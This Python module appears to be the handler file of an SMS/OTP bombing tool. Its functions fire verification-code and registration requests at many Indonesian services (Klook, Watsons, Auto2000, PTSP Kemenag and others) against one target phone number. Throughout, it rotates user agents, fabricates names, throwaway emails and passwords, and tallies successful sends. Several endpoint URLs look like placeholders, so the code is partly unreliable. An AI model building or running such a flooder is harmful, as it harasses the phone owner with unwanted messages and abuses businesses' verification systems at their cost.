#!/usr/bin/env python3
# handlers.py - Handler untuk semua API di targets.py
# Author: GILZZ

import requests
import json
import random
import string
import time
import uuid
from useragents import get_random_user_agent

# ================================================================
# CUSTOM HANDLER UNTUK SETIAP POST_TYPE
# ================================================================

def send_hrsbre_otp(number):
    """HRS-BRE OTP"""
    try:
        url = "https://api.hrsbre.com/api/otp"  # Ganti dengan URL asli
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        resp = requests.post(url, headers=headers, data=payload, timeout=10)
        return resp.status_code, resp.text
    except:
        return 500, ""

def send_erafone_otp(number):
    """EraFone OTP"""
    try:
        url = "https://api.erafone.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        resp = requests.post(url, headers=headers, data=payload, timeout=10)
        return resp.status_code, resp
    except:
        return 500, None

def send_planetban_otp(number):
    """PlanetBan OTP"""
    try:
        url = "https://api.planetban.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_tuneup_otp(number):
    """TuneUp OTP"""
    try:
        url = "https://api.tuneup.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_hashmicro_otp(number):
    """HashMicro OTP - return form data"""
    try:
        return {'phone': number, 'type': 'otp'}
    except:
        return None

def send_klook_otp(number):
    """Klook OTP"""
    try:
        url = "https://api.klook.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_internetrakyat_otp(number):
    """Internet Rakyat OTP"""
    try:
        url = "https://api.internetrakyat.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_ultramilk_register(number):
    """Ultramilk Register"""
    try:
        url = "https://api.ultramilk.com/api/register"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_kaniva_otp(number, name):
    """Kaniva OTP"""
    try:
        url = "https://api.kaniva.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number, "name": name})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_jembatani_otp(number, name, password):
    """Jembatani OTP"""
    try:
        url = "https://api.jembatani.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number, "name": name, "password": password})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_rcx_otp(number, name, email):
    """RCX OTP"""
    try:
        url = "https://api.rcx.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number, "name": name, "email": email})
        return requests.post(url, headers=headers, data=payload, timeout=10, allow_redirects=False)
    except:
        return None

def send_sahabatteknisi_otp(number):
    """Sahabat Teknisi OTP"""
    try:
        url = "https://api.sahabatteknisi.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_auto2000_otp(number):
    """Auto2000 OTP"""
    try:
        url = "https://api.auto2000.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_astra_daihatsu_otp(number):
    """Astra Daihatsu OTP"""
    try:
        url = "https://api.astra-daihatsu.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_royal_canin_otp(number):
    """Royal Canin OTP"""
    try:
        url = "https://api.royalcanin.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_watsons_otp(number):
    """Watsons OTP"""
    try:
        url = "https://api.watsons.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_99co_otp(number):
    """99.co OTP"""
    try:
        url = "https://api.99.co/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_belirumah_otp(number):
    """Beli Rumah OTP"""
    try:
        url = "https://api.belirumah.co.id/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_fastwork_otp(number):
    """Fastwork OTP"""
    try:
        url = "https://api.fastwork.id/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_beautyhaul_otp(number):
    """Beautyhaul OTP"""
    try:
        url = "https://api.beautyhaul.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_hainaya_otp(number):
    """Hainaya OTP"""
    try:
        url = "https://api.hainaya.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_minumyukkaka_otp(number):
    """MinumYukKaka OTP"""
    try:
        url = "https://api.minumyukkaka.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_sidemang_otp(number):
    """SIDEMANG OTP"""
    try:
        url = "https://api.sidemang.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

def send_lapormasbup_otp(number):
    """LaporMasBup OTP"""
    try:
        url = "https://api.lapormasbup.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        resp = requests.post(url, headers=headers, data=payload, timeout=10)
        return resp, False
    except:
        return None, False

def send_ptsp_kemenag_otp(number):
    """PTSP Kemenag OTP"""
    try:
        url = "https://api.ptsp.kemenag.com/api/otp"
        headers = {'Content-Type': 'application/json'}
        payload = json.dumps({"phone": number})
        return requests.post(url, headers=headers, data=payload, timeout=10)
    except:
        return None

# ================================================================
# GENERIC JSON HANDLER (UNTUK POST_TYPE 'json')
# ================================================================

def process_json_api(api, number, target62, ip):
    """Proses API dengan post_type 'json'"""
    try:
        session = requests.Session()
        session.headers.update({'User-Agent': get_random_user_agent()})
        
        url = api.get('url', '').replace('{rand}', str(uuid.uuid4()))
        referer = api.get('referer', '')
        
        if referer:
            try:
                session.get(referer, timeout=8)
            except:
                pass
        
        payload = api['payload']\
            .replace('{number}', str(number))\
            .replace('{rand}', str(uuid.uuid4()))\
            .replace('{ip}', ip)\
            .replace('{raw}', target62)\
            .replace('{name}', 'User' + str(random.randint(100, 999)))\
            .replace('{email}', f'user{random.randint(1000,9999)}@mailnesia.com')\
            .replace('{pw}', 'Pass' + ''.join(random.choices(string.ascii_letters + string.digits, k=6)) + '@1')\
            .replace('{uuid}', str(uuid.uuid4()))
        
        headers = api.get('headers', {}).copy()
        headers['User-Agent'] = get_random_user_agent()
        
        resp = session.post(url, headers=headers, data=payload, timeout=15)
        return resp
    except:
        return None

# ================================================================
# MAIN PROCESS FUNCTION
# ================================================================

def process_target(api, target62, ip, idx, total):
    """Proses satu target API"""
    try:
        name = api.get('name', 'Unknown')
        post_type = api.get('post_type', '')
        number_fmt = api.get('number_fmt', lambda x: x)
        number = number_fmt(target62)
        
        # ===== CUSTOM HANDLER =====
        if post_type == 'hrsbre':
            code, text = send_hrsbre_otp(number)
            return code in [200, 201]
        
        elif post_type == 'erafone':
            code, resp = send_erafone_otp(number)
            return code == 200
        
        elif post_type == 'planetban':
            resp = send_planetban_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'tuneup':
            resp = send_tuneup_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'hashmicro':
            form_data = send_hashmicro_otp(number)
            if form_data:
                url = "https://website-api.hashmicro.com/api/add/3"
                payload = '&'.join([f"{k}={requests.utils.quote(str(v))}" for k, v in form_data.items()])
                resp = requests.post(url, data=payload, timeout=15)
                return resp.status_code in [200, 201]
            return False
        
        elif post_type == 'klook':
            resp = send_klook_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'internetrakyat':
            resp = send_internetrakyat_otp(number)
            if resp and resp.status_code in [200, 201]:
                try:
                    data = resp.json()
                    return data.get("statusCode") == 200
                except:
                    return True
            return False
        
        elif post_type == 'ultramilk':
            resp = send_ultramilk_register(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'kaniva':
            name_rand = 'User' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=4))
            resp = send_kaniva_otp(number, name_rand)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'jembatani':
            name_rand = 'User' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=4))
            password = "Test@" + ''.join(random.choices(string.ascii_letters + string.digits, k=5)) + "#1"
            resp = send_jembatani_otp(number, name_rand, password)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'rcx':
            name_rand = 'User' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=4))
            email = f'user{random.randint(1000,9999)}@mailnesia.com'
            resp = send_rcx_otp(number, name_rand, email)
            return resp and resp.status_code in [302, 303]
        
        elif post_type == 'sahabatteknisi':
            resp = send_sahabatteknisi_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'auto2000':
            resp = send_auto2000_otp(number)
            if resp and resp.status_code == 200:
                try:
                    data = resp.json()
                    return data.get("acknowledge") == 1
                except:
                    return True
            return False
        
        elif post_type == 'astra_daihatsu':
            resp = send_astra_daihatsu_otp(number)
            return resp and resp.status_code == 200
        
        elif post_type == 'royal_canin':
            resp = send_royal_canin_otp(number)
            return resp and resp.status_code == 200
        
        elif post_type == 'watsons':
            resp = send_watsons_otp(number)
            return resp and resp.status_code == 200
        
        elif post_type == '99co':
            resp = send_99co_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'belirumahco':
            resp = send_belirumah_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'fastworkid':
            resp = send_fastwork_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'beautyhaul':
            resp = send_beautyhaul_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'hainaya':
            resp = send_hainaya_otp(number)
            return resp and resp.status_code in [200, 201, 409]
        
        elif post_type == 'minumyukkaka':
            resp = send_minumyukkaka_otp(number)
            if resp and resp.status_code == 200:
                try:
                    data = resp.json()
                    return data.get('IsSuccess') == True
                except:
                    return True
            return False
        
        elif post_type == 'sidemang':
            resp = send_sidemang_otp(number)
            if resp and resp.status_code == 200:
                try:
                    data = resp.json()
                    return data.get('otpDispatched') == True
                except:
                    return True
            return False
        
        elif post_type == 'lapormasbup':
            resp, is_resend = send_lapormasbup_otp(number)
            return resp and resp.status_code in [200, 201]
        
        elif post_type == 'ptspkemenag':
            resp = send_ptsp_kemenag_otp(number)
            return resp and resp.status_code in [200, 201]
        
        # ===== JSON HANDLER =====
        elif post_type == 'json':
            resp = process_json_api(api, number, target62, ip)
            if resp and resp.status_code in [200, 201, 202]:
                return True
            elif resp and resp.status_code == 429:
                return False
            else:
                if resp:
                    text = resp.text.lower() if resp.text else ""
                    keywords = api.get('success_on', ['success'])
                    return any(kw.lower() in text for kw in keywords)
                return False
        
        else:
            return False
            
    except Exception as e:
        return False